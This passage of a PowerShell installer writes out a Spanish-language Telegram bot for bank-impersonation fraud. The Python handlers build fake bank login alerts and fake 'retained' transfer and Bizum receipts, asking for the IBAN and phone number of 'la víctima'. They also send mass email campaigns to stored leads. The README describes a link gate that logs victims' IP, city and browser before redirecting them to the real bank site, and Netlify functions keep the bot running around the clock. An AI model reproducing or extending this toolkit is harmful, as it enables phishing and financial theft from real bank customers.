            "Uso: <code>/info 600112233</code> (también DNI, nº lead o email)", parse_mode="HTML")
    res = leads.buscar(" ".join(ctx.args))
    if not res:
        return await update.message.reply_text("Sin resultados.")
    for r in res[:5]:
        await update.message.reply_text(ficha(r), parse_mode="HTML")

async def cmd_vaciar(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(f"<b>Base borrada</b> · {leads.vaciar()} registros",
                                    parse_mode="HTML")

def _partes(q) -> list[str]:
    return (q.data or "").split(":")

async def actions(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query; await q.answer()
    p = _partes(q)
    accion = p[0]

    if accion == "home":
        return await q.message.reply_text("Elige el banco:", reply_markup=kb_bancos("b"))

    if accion == "gate" and len(p) > 1:
        activo = p[1] == "1"
        if activo and not config.puerta_url():
            return await q.message.reply_text(
                "Falta la URL pública. Define GATE_URL y reinicia.")
        config.guardar_ajustes({"gate_on": activo})
        return await q.message.reply_text(
            f"Puerta  <b>{'ACTIVA' if activo else 'APAGADA'}</b>", parse_mode="HTML")

    # Ojo: la lista de bancos sale con el prefijo "enlb" para no chocar con "enl".
    if accion == "enl" and len(p) == 1:
        return await q.message.reply_text(
            cabecera("ENLACE DE SEGUIMIENTO") + "\n¿De qué banco?",
            parse_mode="HTML", reply_markup=kb_bancos("enlb"))

    if accion == "enlb" and len(p) > 1:
        return await q.message.reply_text(
            f"<b>{BANKS[p[1]]['name']}</b> · ¿qué plantilla?",
            parse_mode="HTML", reply_markup=kb_plantillas("enlt", p[1]))

    if accion == "enlt" and len(p) > 2:
        return await _lanzar_enlace(q.message, p[1], p[2])

    if accion == "leads":
        return await cmd_leads(update, ctx)

    if accion == "ver":
        return await q.message.reply_text(
            cabecera("VISTAS PREVIAS") + "\nElige el banco:",
            parse_mode="HTML", reply_markup=kb_bancos("prev"))

    if accion == "prev" and len(p) > 1:
        return await q.message.reply_text(
            f"<b>{BANKS[p[1]]['name']}</b> · ¿qué plantilla?",
            parse_mode="HTML", reply_markup=kb_plantillas("prevt", p[1]))

    if accion == "prevt" and len(p) > 2:
        return await _preview(q.message, p[1], p[2])

    if accion == "html" and len(p) > 2:
        with open(PREVIEW_DIR / f"{p[2]}_{p[1]}.html", "rb") as f:
            return await q.message.reply_document(f, filename=f"{p[2]}_{p[1]}.html",
                                                  caption="Plantilla HTML del correo.")

    if accion == "cfg" and len(p) > 1:
        poner_flujo(q.message.chat_id, q.from_user.id, {"step": "cfg_email", "banco": p[1]})
        return await q.message.reply_text(
            cabecera(f"CONFIGURAR {BANKS[p[1]]['name'].upper()}") + "\n"
            "Paso 1 de 2 · escribe el <b>correo remitente</b> de este banco:",
            parse_mode="HTML", reply_markup=ForceReply())

    if accion == "b" and len(p) > 1:
        k = p[1]
        if config.en_mantenimiento(k):
            return await q.message.reply_text(
                f"🔧 <b>{BANKS[k]['name']} está en mantenimiento.</b>",
                parse_mode="HTML", reply_markup=kb_bancos("b"))
        return await q.message.reply_text(
            cabecera(BANKS[k]["name"].upper()) + "\n¿Qué documento?",
            parse_mode="HTML", reply_markup=kb_banco(k))

    if accion == "one" and len(p) == 1:
        return await q.message.reply_text(
            cabecera("ENVÍO INDIVIDUAL") + "\n¿De qué banco?",
            parse_mode="HTML", reply_markup=kb_bancos("uno"))

    if accion == "uno" and len(p) > 1:
        if config.en_mantenimiento(p[1]):
            return await q.message.reply_text(
                f"🔧 <b>{BANKS[p[1]]['name']} está en mantenimiento.</b>\n"
                "Elige otro banco:", parse_mode="HTML", reply_markup=kb_bancos("uno"))
        return await q.message.reply_text(
            f"<b>{BANKS[p[1]]['name']}</b> · ¿qué plantilla?",
            parse_mode="HTML", reply_markup=kb_plantillas("unot", p[1]))

    if accion == "unot" and len(p) > 2:
        banco, plantilla = p[1], p[2]
        poner_flujo(q.message.chat_id, q.from_user.id,
                    {"step": "email", "banco": banco, "plantilla": plantilla})
        cred = config.credenciales(banco)
        extra = "" if config.pide_ciudad(plantilla) else "\n<i>Solo informativa: no se pedirá ciudad.</i>"
        return await q.message.reply_text(
            cabecera(f"ENVÍO · {BANKS[banco]['name'].upper()} · {PLANTILLAS[plantilla]['name'].upper()}") + "\n"
            f"Desde  <code>{esc(cred['from_email'] or 'sin definir')}</code>\n"
            "Escribe el <b>correo destino</b>:" + extra,
            parse_mode="HTML", reply_markup=ForceReply())

    if accion == "u" and len(p) > 1:
        poner_flujo(q.message.chat_id, q.from_user.id,
                    {"step": "email", "banco": p[1], "plantilla": config.TPL_SESION})
        return await q.message.reply_text(
            cabecera("AVISO DE INICIO DE SESIÓN") + "\nEscribe el <b>correo destino</b>:",
            parse_mode="HTML", reply_markup=ForceReply())

    if accion == "a" and len(p) > 1:
        poner_flujo(q.message.chat_id, q.from_user.id,
                    {"step": "email", "banco": p[1], "plantilla": config.TPL_AGENTE})
        return await q.message.reply_text(
            cabecera("FICHA DEL AGENTE") + "\nEscribe el <b>correo destino</b>.",
            parse_mode="HTML", reply_markup=ForceReply())

    if accion == "t" and len(p) > 1:
        poner_flujo(q.message.chat_id, q.from_user.id,
                    {"step": "email", "banco": p[1], "plantilla": config.TPL_TRANSFER})
        return await q.message.reply_text(
            cabecera("JUSTIFICANTE DE TRANSFERENCIA RETENIDA") + "\n"
            "Escribe el <b>correo destino</b>.\n"
            "<i>Después pediré IBAN y nombre del titular y del beneficiario.</i>",
            parse_mode="HTML", reply_markup=ForceReply())

    if accion == "z" and len(p) > 1:
        poner_flujo(q.message.chat_id, q.from_user.id,
                    {"step": "email", "banco": p[1], "plantilla": config.TPL_BIZUM})
        return await q.message.reply_text(
            cabecera("JUSTIFICANTE DE BIZUM RETENIDO") + "\n"
            "Escribe el <b>correo destino</b>.\n"
            "<i>Después pediré número y nombre del titular y del beneficiario.</i>",
            parse_mode="HTML", reply_markup=ForceReply())

    if accion == "mass" and len(p) == 1:
        return await q.message.reply_text(
            cabecera("CAMPAÑA") + "\n¿De qué banco?",
            parse_mode="HTML", reply_markup=kb_bancos("mas"))

    if accion == "mas" and len(p) > 1:
        if config.en_mantenimiento(p[1]):
            return await q.message.reply_text(
                f"🔧 <b>{BANKS[p[1]]['name']} está en mantenimiento.</b>\n"
                "Elige otro banco:", parse_mode="HTML", reply_markup=kb_bancos("mas"))
        return await q.message.reply_text(
            f"<b>{BANKS[p[1]]['name']}</b> · ¿qué plantilla?",
            parse_mode="HTML", reply_markup=kb_plantillas("mast", p[1]))

    if accion == "mast" and len(p) > 2:
        banco, plantilla = p[1], p[2]
        n = len(leads.con_email())
        if not n:
            return await q.message.reply_text("No hay leads con email.")
        cred = config.credenciales(banco)
        poner_flujo(q.message.chat_id, q.from_user.id,
                    {"step": "confirmar", "banco": banco, "plantilla": plantilla})
        return await q.message.reply_text(
            cabecera(f"CONFIRMAR · {BANKS[banco]['name'].upper()} · {PLANTILLAS[plantilla]['name'].upper()}") + "\n"
            f"Desde  <code>{esc(cred['from_email'] or 'sin definir')}</code>\n"
            f"Destinatarios  <b>{n}</b>\n"
            f"Pausa  <b>{int(config.DELAY)} s</b>\n"
            "¿Lanzo?",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup([[
                InlineKeyboardButton("🚀  Lanzar", callback_data=f"go:{banco}:{plantilla}"),
                InlineKeyboardButton("Cancelar", callback_data="no")]]))

    if accion == "no":
        borrar_flujo(q.message.chat_id)
        return await q.message.reply_text("Cancelado.")

    if accion == "go" and len(p) > 2:
        borrar_flujo(q.message.chat_id)
        await q.message.reply_text(
            f"<b>Campaña en curso · {BANKS[p[1]]['name']} · {PLANTILLAS[p[2]]['name']}</b>",
            parse_mode="HTML")
        asyncio.create_task(run_campaign(q.message, ctx, p[1], p[2]))

def _importe(txt: str) -> float | None:
    t = txt.replace("€", "").replace("EUR", "").replace(" ", "").strip()
    if not t:
        return None
    if "," in t:
        t = t.replace(".", "").replace(",", ".")
    try:
        v = float(t)
    except ValueError:
        return None
    return v if v > 0 else None

def _iban(txt: str) -> str | None:
    v = re.sub(r"\s", "", txt).upper()
    if not RE_IBAN.match(v) or len(v) < 15:
        return None
    return " ".join(v[i:i + 4] for i in range(0, len(v), 4))

def _telefono(txt: str) -> str | None:
    v = re.sub(r"\D", "", txt)
    if v.startswith("34") and len(v) > 9:
        v = v[2:]
    if len(v) != 9 or v[0] not in "67":
        return None
    return f"{v[:3]} {v[3:5]} {v[5:7]} {v[7:]}"

async def _enviar(update, ctx, f: dict):
    chat_id = update.effective_chat.id
    banco = f.get("banco", BANK_KEY)
    plantilla = f.get("plantilla", config.TPL_SESION)
    borrar_flujo(chat_id)

    email = f["email"]
    nombre = f.get("nombre", "")
    ciudad = f.get("ciudad") or None
    lead = {"email": email, "nombre": nombre}
    if plantilla == config.TPL_TRANSFER:
        lead.update({"iban": f.get("iban", ""), "titular": f.get("titular", ""),
                     "iban_benef": f.get("iban_benef", ""), "benef": f.get("benef", ""),
                     "importe": f.get("importe", 0)})
    elif plantilla == config.TPL_BIZUM:
        lead.update({"tel_tit": f.get("tel_tit", ""), "titular": f.get("titular", ""),
                     "tel_benef": f.get("tel_benef", ""), "benef": f.get("benef", ""),
                     "importe": f.get("importe", 0)})

    cred = config.credenciales(banco)
    resumen = (
        f"Banco  <b>{esc(BANKS[banco]['name'])}</b>\n"
        f"Plantilla  <b>{esc(PLANTILLAS[plantilla]['name'])}</b>\n"
        f"Desde  <code>{esc(cred['from_email'] or 'sin definir')}</code>\n"
        f"Para  <code>{esc(email)}</code>"
    )
    if nombre:
        resumen += f"\nNombre  {esc(nombre)}"
    if plantilla == config.TPL_TRANSFER:
        resumen += (f"\nTitular  {esc(f.get('titular'))}"
                    f"\nIBAN titular  <code>{esc(f.get('iban'))}</code>"
                    f"\nBeneficiario  {esc(f.get('benef'))}"
                    f"\nIBAN destino  <code>{esc(f.get('iban_benef'))}</code>"
                    f"\nImporte  <b>{esc(datagen.eur(float(f.get('importe') or 0)))}</b>"
                    f"\nEstado  <b>RETENIDA</b>")
    elif plantilla == config.TPL_BIZUM:
        resumen += (f"\nTitular  {esc(f.get('titular'))}"
                    f"\nNúmero titular  <code>{esc(f.get('tel_tit'))}</code>"
                    f"\nBeneficiario  {esc(f.get('benef'))}"
                    f"\nNúmero destino  <code>{esc(f.get('tel_benef'))}</code>"
                    f"\nImporte  <b>{esc(datagen.eur(float(f.get('importe') or 0)))}</b>"
                    f"\nEstado  <b>RETENIDO</b>")
    elif ciudad:
        resumen += f"\nAnterior  {esc(ciudad)}"
    if config.puerta_activa():
        resumen += "\nSeguimiento  <b>activo</b>"

    m = await update.message.reply_text(cabecera("ENVIANDO") + "\n" + resumen,
                                        parse_mode="HTML")
    try:
        await asyncio.to_thread(mailer.send_one, lead, banco, ciudad, plantilla)
        await m.edit_text(cabecera("ENVIADO") + "\n" + resumen, parse_mode="HTML")
    except Exception as e:
        await m.edit_text(f"<b>Error</b>\n<code>{esc(e)}</code>", parse_mode="HTML")

async def on_text(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    chat_id = update.effective_chat.id
    uid = update.effective_user.id
    f = flujo_de(chat_id, uid)
    if not f:
        return
    txt = (update.message.text or "").strip()
    if not txt:
        return
    paso = f.get("step")

    if paso == "cfg_email":
        if "@" not in txt or "." not in txt.split("@")[-1]:
            return await update.message.reply_text("Correo no válido, escríbelo de nuevo:",
                                                   reply_markup=ForceReply())
        f["email"] = txt
        f["step"] = "cfg_clave"
        actualizar_flujo(chat_id, f)
        return await update.message.reply_text(
            f"Paso 2 de 2 · pega la <b>clave de Brevo</b> (<code>xkeysib-</code>) o la "
            f"<b>contraseña de aplicación</b> de {BANKS[f['banco']]['name']}:",
            parse_mode="HTML", reply_markup=ForceReply())

    if paso == "cfg_clave":
        clave = txt.replace(" ", "")
        if len(clave) < 8:
            return await update.message.reply_text("Clave demasiado corta, pégala otra vez:",
                                                   reply_markup=ForceReply())
        banco, email = f["banco"], f["email"]
        if clave.startswith("xkeysib-"):
            config.guardar_ajustes({f"{banco}_from": email, f"{banco}_brevo": clave})
            via = "API Brevo"
        else:
            config.guardar_ajustes({f"{banco}_from": email, f"{banco}_pass": clave,
                                    f"{banco}_brevo": ""})
            via = "SMTP"
        borrar_flujo(chat_id)
        return await update.message.reply_text(
            cabecera(f"GUARDADO · {BANKS[banco]['name'].upper()}") + "\n"
            f"Remitente  <code>{esc(email)}</code>\nTransporte  <b>{via}</b>",
            parse_mode="HTML")

    if paso == "email":
        if "@" not in txt or "." not in txt.split("@")[-1]:
            return await update.message.reply_text("Correo no válido, escríbelo de nuevo:",
                                                   reply_markup=ForceReply())
        f["email"] = txt
        if f.get("plantilla") == config.TPL_TRANSFER:
            f["step"] = "iban_tit"
            actualizar_flujo(chat_id, f)
            return await update.message.reply_text(
                "Paso <b>1/5</b> · IBAN del <b>titular</b> (la víctima), 24 caracteres.\n"
                "Ejemplo: <code>ES9121000418450200051332</code>", parse_mode="HTML",
                reply_markup=ForceReply())
        if f.get("plantilla") == config.TPL_BIZUM:
            f["step"] = "tel_tit"
            actualizar_flujo(chat_id, f)
            return await update.message.reply_text(
                "Paso <b>1/5</b> · número de móvil del <b>titular</b> (la víctima).\n"
                "Ejemplo: <code>612 34 56 78</code>", parse_mode="HTML",
                reply_markup=ForceReply())
        f["step"] = "nombre"
        actualizar_flujo(chat_id, f)
        return await update.message.reply_text("Nombre del destinatario:",
                                               reply_markup=ForceReply())

    if paso == "iban_tit":
        iban = _iban(txt)
        if not iban:
            return await update.message.reply_text(
                "IBAN del titular no válido. Debe empezar por dos letras y dos dígitos:",
                reply_markup=ForceReply())
        f["iban"] = iban
        f["step"] = "titular"
        actualizar_flujo(chat_id, f)
        return await update.message.reply_text(
            f"IBAN titular  <code>{esc(iban)}</code>\n"
            "Paso <b>2/5</b> · nombre y apellidos completos del <b>titular</b>:",
            parse_mode="HTML", reply_markup=ForceReply())

    if paso == "tel_tit":
        tel = _telefono(txt)
        if not tel:
            return await update.message.reply_text(
                "Número no válido. Debe ser un móvil español de 9 cifras que empiece por 6 o 7:",
                reply_markup=ForceReply())
        f["tel_tit"] = tel
        f["step"] = "titular"
        actualizar_flujo(chat_id, f)
        return await update.message.reply_text(
            f"Número titular  <code>{esc(tel)}</code>\n"
            "Paso <b>2/5</b> · nombre y apellidos completos del <b>titular</b>:",
            parse_mode="HTML", reply_markup=ForceReply())

    if paso == "titular":
        if len(txt) < 5:
            return await update.message.reply_text("Nombre demasiado corto, escríbelo completo:",
                                                   reply_markup=ForceReply())
        f["titular"] = txt
        if f.get("plantilla") == config.TPL_BIZUM:
            f["step"] = "tel_benef"
            actualizar_flujo(chat_id, f)
            return await update.message.reply_text(
                f"Titular  <b>{esc(txt)}</b>\n"
                "Paso <b>3/5</b> · número de móvil del <b>beneficiario</b>:\n"
                "Ejemplo: <code>698 76 54 32</code>", parse_mode="HTML",
                reply_markup=ForceReply())
        f["step"] = "iban_benef"
        actualizar_flujo(chat_id, f)
        return await update.message.reply_text(
            f"Titular  <b>{esc(txt)}</b>\n"
            "Paso <b>3/5</b> · IBAN del <b>beneficiario</b>:\n"
            "Ejemplo: <code>ES7600491500051234567892</code>",
            parse_mode="HTML", reply_markup=ForceReply())

    if paso == "iban_benef":
        iban = _iban(txt)
        if not iban:
            return await update.message.reply_text(
                "IBAN del beneficiario no válido. Debe empezar por dos letras y dos dígitos:",
                reply_markup=ForceReply())
        f["iban_benef"] = iban
        f["step"] = "benef"
        actualizar_flujo(chat_id, f)
        return await update.message.reply_text(
            f"IBAN destino  <code>{esc(iban)}</code>\n"
            "Paso <b>4/5</b> · nombre y apellidos completos del <b>beneficiario</b>:",
            parse_mode="HTML", reply_markup=ForceReply())

    if paso == "tel_benef":
        tel = _telefono(txt)
        if not tel:
            return await update.message.reply_text(
                "Número no válido. Debe ser un móvil español de 9 cifras que empiece por 6 o 7:",
                reply_markup=ForceReply())
        f["tel_benef"] = tel
        f["step"] = "benef"
        actualizar_flujo(chat_id, f)
        return await update.message.reply_text(
            f"Número destino  <code>{esc(tel)}</code>\n"
            "Paso <b>4/5</b> · nombre y apellidos completos del <b>beneficiario</b>:",
            parse_mode="HTML", reply_markup=ForceReply())

    if paso == "benef":
        if len(txt) < 5:
            return await update.message.reply_text("Nombre demasiado corto, escríbelo completo:",
                                                   reply_markup=ForceReply())
        f["benef"] = txt
        f["step"] = "importe"
        actualizar_flujo(chat_id, f)
        return await update.message.reply_text(
            f"Beneficiario  <b>{esc(txt)}</b>\n"
            "Paso <b>5/5</b> · <b>importe</b> en euros:",
            parse_mode="HTML", reply_markup=ForceReply())

    if paso == "importe":
        valor = _importe(txt)
        if valor is None:
            return await update.message.reply_text("Importe no válido. Ejemplo: <code>1250,40</code>",
                                                   parse_mode="HTML", reply_markup=ForceReply())
        f["importe"] = valor
        return await _enviar(update, ctx, f)

    if paso == "nombre":
        if len(txt) < 2:
            return await update.message.reply_text("Nombre demasiado corto, escríbelo de nuevo:",
                                                   reply_markup=ForceReply())
        f["nombre"] = txt
        if not config.pide_ciudad(f.get("plantilla", config.TPL_SESION)):
            return await _enviar(update, ctx, f)
        f["step"] = "ciudad"
        actualizar_flujo(chat_id, f)
        return await update.message.reply_text("Ciudad de la conexión anterior:",
                                               reply_markup=ForceReply())

    if paso == "ciudad":
        if len(txt) < 2:
            return await update.message.reply_text("Ciudad demasiado corta, escríbela de nuevo:",
                                                   reply_markup=ForceReply())
        f["ciudad"] = txt
        return await _enviar(update, ctx, f)

async def run_campaign(message, ctx, bank_key: str, plantilla: str):
    lista = leads.con_email()
    stop = threading.Event()
    ctx.chat_data["stop"] = stop
    b = config.bank(bank_key)
    m = await message.reply_text(
        f"<b>{b['name']} · {PLANTILLAS[plantilla]['name']}</b>\n<b>0</b>/{len(lista)}",
        parse_mode="HTML")
    loop = asyncio.get_running_loop()

    def cb(i, total, ok, fail):
        if i % 5 == 0 or i == total:
            pct = int(i * 100 / total)
            asyncio.run_coroutine_threadsafe(
                m.edit_text(f"<b>{pct}%</b>  {i}/{total}\n<code>ok {ok} · fallos {fail}</code>",
                            parse_mode="HTML"), loop)

    ok, fail = await asyncio.to_thread(mailer.campaign, lista, bank_key, plantilla, cb, stop)
    await m.edit_text(
        cabecera(f"CAMPAÑA FINALIZADA · {b['name']}") + "\n"
        f"Enviados  <b>{ok}</b>\nFallos  <b>{fail}</b>", parse_mode="HTML")

async def parar(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
    s = ctx.chat_data.get("stop")
    if s:
        s.set(); await update.message.reply_text("Deteniendo…")
    else:
        await update.message.reply_text("No hay campaña activa.")

def main():
    asyncio.set_event_loop(asyncio.new_event_loop())
    if not config.BOT_TOKEN:
        print("FALTA BOT_TOKEN. Arranca con run.bat para configurarlo.")
        raise SystemExit(1)

    _preflight()

    puerto = os.getenv("PORT")
    if puerto:
        threading.Thread(target=gate.servir, args=(int(puerto),), daemon=True).start()
        print(f"Puerta y salud en :{puerto}")

    gate.LOOP = asyncio.get_event_loop()

    for intento in range(1, 21):
        try:
            app = _construir()
            _handlers(app)
            gate.APP = app
            print(f"Conectando con Telegram (intento {intento})...")
            _arrancar(app)
            return
        except NetworkError as ex:
            print(f"Fallo de red: {ex}")
            if intento == 20:
                raise
            espera = min(30, 5 * intento)
            print(f"Reintento en {espera}s...")
            time.sleep(espera)

if __name__ == "__main__":
    main()
'@

Write-File (Join-Path $Root "red.bat") @'
@echo off
cd /d "%~dp0"
echo == DNS ==
nslookup api.telegram.org
echo == TCP 443 ==
powershell -NoProfile -Command "Test-NetConnection api.telegram.org -Port 443 | Select-Object -ExpandProperty TcpTestSucceeded"
echo == HTTPS ==
curl.exe -sS -o NUL -w "HTTP %%{http_code}\n" https://api.telegram.org
echo == TLS con Python ==
".venv\Scripts\python.exe" -c "import socket,ssl;h='api.telegram.org';s=socket.create_connection((h,443),15);c=ssl.create_default_context();t=c.wrap_socket(s,server_hostname=h);print('TLS OK',t.version())"
pause
'@

Write-File (Join-Path $Root "deps.bat") @'
@echo off
cd /d "%~dp0"
if not exist ".venv\Scripts\python.exe" ( python -m venv .venv )
".venv\Scripts\python.exe" -m pip install --upgrade pip
".venv\Scripts\python.exe" -m pip install "httpx>=0.27,<0.28"
".venv\Scripts\python.exe" -m pip install -r requirements.txt
".venv\Scripts\python.exe" -c "import telegram, reportlab, openpyxl, dotenv, PIL; print('OK')"
pause
'@

Write-File (Join-Path $Root "run.bat") @'
@echo off
setlocal
cd /d "%~dp0"
if not exist ".venv\Scripts\python.exe" (
  python -m venv .venv
  ".venv\Scripts\python.exe" -m pip install "httpx>=0.27,<0.28"
  ".venv\Scripts\python.exe" -m pip install -r requirements.txt
)
".venv\Scripts\python.exe" -c "import telegram, reportlab, openpyxl, dotenv, PIL" >nul 2>&1
if errorlevel 1 ( ".venv\Scripts\python.exe" -m pip install -r requirements.txt )
".venv\Scripts\python.exe" -c "import httpx,sys;sys.exit(0 if httpx.__version__<'0.28' else 1)" >nul 2>&1
if errorlevel 1 (
  echo Corrigiendo httpx...
  ".venv\Scripts\python.exe" -m pip install "httpx>=0.27,<0.28"
)
".venv\Scripts\python.exe" preparar.py
if errorlevel 1 ( echo Fallo la configuracion & pause & exit /b 1 )
echo Arrancando bot...
".venv\Scripts\python.exe" bot.py
pause
'@

Write-File (Join-Path $Root "pdfs.bat") @'
@echo off
cd /d "%~dp0"
".venv\Scripts\python.exe" pdf_gen.py
echo PDF en .\pdf
pause
'@

Write-File (Join-Path $Root "README.md") @'
# bank-alert-bot

Arranque local: run.bat.

## Web con mando

`web\` es el panel. Ademas de entregar el codigo, ENCIENDE y MANTIENE el bot:

- `netlify/functions/encender.js`   dispara un deploy en Render por API.
- `netlify/functions/apagar.js`     suspende el servicio.
- `netlify/functions/estado.js`     devuelve salud y estado del servicio.
- `netlify/functions/vigia.js`      cron cada 10 min: ping a /health y deploy
  automatico si esta caido. Esto es lo que lo mantiene vivo 24h.

Los datos de conexion (BOT_URL, RENDER_API_KEY, RENDER_SERVICE_ID) se guardan
en el navegador y viajan en cabeceras. Para el cron, sin navegador, se leen de
las variables de entorno del sitio en Netlify con esos mismos nombres.

Sube la carpeta `web\` a Netlify (arrastrar en app.netlify.com/drop) y abre la
pagina: el panel comprueba el estado y arranca el bot solo si esta caido.

## Plantillas

El correo es solo mensaje: logo pequeno, saludo y parrafos. Los datos van en el
PDF adjunto, que el destinatario tiene que abrir.

- sesion: aviso de nuevo inicio de sesion. Pide ciudad (conexion anterior).
- agente: ficha del agente que llama. NO pide ciudad. Solo DNI.
- transferencia: justificante RETENIDO. IBAN y nombre del titular, IBAN y nombre
  del beneficiario, importe.
- bizum: justificante RETENIDO. Movil y nombre del titular, movil y nombre del
  beneficiario, importe.

## Puerta de enlace con seguimiento

/v/<tok> registra IP, ciudad, operador, equipo y navegador, avisa al Telegram y
redirige al Area de Clientes real. Panel en /panel/<secreto>. /puerta activa o
apaga. La URL sale de GATE_URL o RENDER_EXTERNAL_URL.

## Numeros

phone = atencion al cliente (9xx). phone_apartado = apartado de prevencion (6xx).

## Mantenimiento

Kutxabank bloqueado con mantenimiento=True. Para reactivar: False.

## Remitente por banco

/setup. /diag muestra el estado de los tres y de la puerta.

## Red

red.bat comprueba DNS, TCP, HTTPS y TLS. httpx fijado a 0.27.x.
'@

Write-Head "Web"

Write-File (Join-Path $Root "web\netlify.toml") @'
[build]
  publish = "."
  functions = "netlify/functions"

[functions]
  node_bundler = "esbuild"

[[redirects]]
  from = "/api/*"
  to = "/.netlify/functions/:splat"
  status = 200

[[headers]]
  for = "/*"
  [headers.values]
    X-Frame-Options = "SAMEORIGIN"
    Referrer-Policy = "no-referrer"
    X-Content-Type-Options = "nosniff"
'@

Write-File (Join-Path $Root "web\netlify\functions\_render.js") @'
const API = "https://api.render.com/v1";

function datos(event) {
  const h = event.headers || {};
  const q = event.queryStringParameters || {};
  return {
    url: String(h["x-bot-url"] || q.url || process.env.BOT_URL || "").replace(/\/+$/, ""),
    clave: h["x-render-key"] || q.key || process.env.RENDER_API_KEY || "",
    sid: h["x-render-id"] || q.sid || process.env.RENDER_SERVICE_ID || ""
  };
}

function cors() {
  return {
    "Access-Control-Allow-Origin": "*",
    "Access-Control-Allow-Headers": "content-type,x-bot-url,x-render-key,x-render-id",
    "Access-Control-Allow-Methods": "GET,POST,OPTIONS",
    "Cache-Control": "no-store"
  };
}

function json(codigo, cuerpo) {
  return {
    statusCode: codigo,
    headers: Object.assign({ "Content-Type": "application/json; charset=utf-8" }, cors()),
    body: JSON.stringify(cuerpo)
  };
}

async function conTiempo(url, opciones, ms) {
  const ctl = new AbortController();
  const t = setTimeout(() => ctl.abort(), ms);
  try {
    return await fetch(url, Object.assign({ signal: ctl.signal }, opciones));
  } finally {
    clearTimeout(t);
  }
}

async function salud(url) {
  const ini = Date.now();
  try {
    const r = await conTiempo(url + "/health", { method: "GET" }, 7000);
    return { vivo: r.ok, codigo: r.status, ms: Date.now() - ini };
  } catch (e) {
    return { vivo: false, codigo: 0, ms: Date.now() - ini, error: String(e.message || e) };
  }
}

async function servicio(sid, clave) {
  if (!sid || !clave) return null;
  try {
    const r = await conTiempo(API + "/services/" + encodeURIComponent(sid), {
      headers: { Authorization: "Bearer " + clave, Accept: "application/json" }
    }, 8000);
    if (!r.ok) return { error: "HTTP " + r.status };
    const j = await r.json();
    const s = j.service || j;
    return {
      suspendido: s.suspended === "suspended" || s.suspended === true,
      estado: s.suspended || "",
      nombre: s.name || "",
      tipo: s.type || ""
    };
  } catch (e) {
    return { error: String(e.message || e) };
  }
}

async function desplegar(sid, clave) {
  const r = await conTiempo(API + "/services/" + encodeURIComponent(sid) + "/deploys", {
    method: "POST",
    headers: {
      Authorization: "Bearer " + clave,
      Accept: "application/json",
      "Content-Type": "application/json"
    },
    body: JSON.stringify({ clearCache: "do_not_clear" })
  }, 12000);
  const texto = await r.text();
  return { ok: r.ok, codigo: r.status, cuerpo: texto.slice(0, 400) };
}

async function suspender(sid, clave) {
  const r = await conTiempo(API + "/services/" + encodeURIComponent(sid) + "/suspend", {
    method: "POST",
    headers: { Authorization: "Bearer " + clave, Accept: "application/json" }
  }, 12000);
  return { ok: r.ok, codigo: r.status };
}

async function reanudar(sid, clave) {
  const r = await conTiempo(API + "/services/" + encodeURIComponent(sid) + "/resume", {
    method: "POST",
    headers: { Authorization: "Bearer " + clave, Accept: "application/json" }
  }, 12000);
  return { ok: r.ok, codigo: r.status };
}

module.exports = { datos, cors, json, salud, servicio, desplegar, suspender, reanudar };
'@

Write-File (Join-Path $Root "web\netlify\functions\estado.js") @'
const R = require("./_render");

exports.handler = async (event) => {
  if (event.httpMethod === "OPTIONS") return { statusCode: 204, headers: R.cors(), body: "" };
  const d = R.datos(event);
  if (!d.url) {
    return R.json(200, { configurado: false, vivo: false, motivo: "sin-url" });
  }
  const [s, sv] = await Promise.all([R.salud(d.url), R.servicio(d.sid, d.clave)]);
  return R.json(200, {
    configurado: true,
    vivo: s.vivo,
    codigo: s.codigo,
    ms: s.ms,
    servicio: sv,
    url: d.url,
    hora: new Date().toISOString()
  });
};
'@

Write-File (Join-Path $Root "web\netlify\functions\encender.js") @'
const R = require("./_render");

exports.handler = async (event) => {
  if (event.httpMethod === "OPTIONS") return { statusCode: 204, headers: R.cors(), body: "" };
  const d = R.datos(event);
  if (!d.url) return R.json(400, { ok: false, motivo: "sin-url" });

  const ya = await R.salud(d.url);
  if (ya.vivo) return R.json(200, { ok: true, ya: true, mensaje: "Ya estaba en marcha" });

  if (!d.sid || !d.clave) {
    return R.json(400, { ok: false, motivo: "sin-credenciales" });
  }
  await R.reanudar(d.sid, d.clave);
  const r = await R.desplegar(d.sid, d.clave);
  return R.json(r.ok ? 200 : 502, { ok: r.ok, codigo: r.codigo, detalle: r.cuerpo });
};
'@

Write-File (Join-Path $Root "web\netlify\functions\apagar.js") @'
const R = require("./_render");

exports.handler = async (event) => {
  if (event.httpMethod === "OPTIONS") return { statusCode: 204, headers: R.cors(), body: "" };
  const d = R.datos(event);
  if (!d.sid || !d.clave) return R.json(400, { ok: false, motivo: "sin-credenciales" });
  const r = await R.suspender(d.sid, d.clave);
  return R.json(r.ok ? 200 : 502, { ok: r.ok, codigo: r.codigo });
};
'@

Write-File (Join-Path $Root "web\netlify\functions\vigia.js") @'
const R = require("./_render");

// Cron de Netlify. Sin navegador, asi que solo variables de entorno.
exports.config = { schedule: "*/10 * * * *" };

exports.handler = async () => {
  const d = R.datos({ headers: {}, queryStringParameters: {} });
  if (!d.url) return R.json(200, { ok: false, motivo: "sin-url" });

  const s = await R.salud(d.url);
  if (s.vivo) return R.json(200, { ok: true, vivo: true, ms: s.ms });

  if (!d.sid || !d.clave) return R.json(200, { ok: false, vivo: false, motivo: "sin-credenciales" });

  await R.reanudar(d.sid, d.clave);
  const r = await R.desplegar(d.sid, d.clave);
  return R.json(200, { ok: r.ok, vivo: false, relanzado: r.ok, codigo: r.codigo });
};
'@

$webHtml = @'
<!doctype html>
<html lang="es">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<meta name="color-scheme" content="dark">
<title>bank-alert-bot · mando</title>
<meta name="description" content="Mando del bot de alertas bancarias: encendido, vigilancia 24h y entrega del código.">
<style>
  :root{
    --bg:#0a0e13; --panel:#121a24; --panel2:#161f2b;
    --line:#1f2b39; --line2:#2a3a4d;
    --txt:#dfe7ef; --dim:#8fa1b3; --dim2:#63758a;
    --azul:#0aa2d8; --rojo:#e11d2e; --ambar:#e0a200; --verde:#2bb673;
    --mono:ui-monospace,SFMono-Regular,Menlo,Consolas,"Liberation Mono",monospace;
  }
  *{box-sizing:border-box}
  html{scroll-behavior:smooth}
  body{
    margin:0;color:var(--txt);
    background:
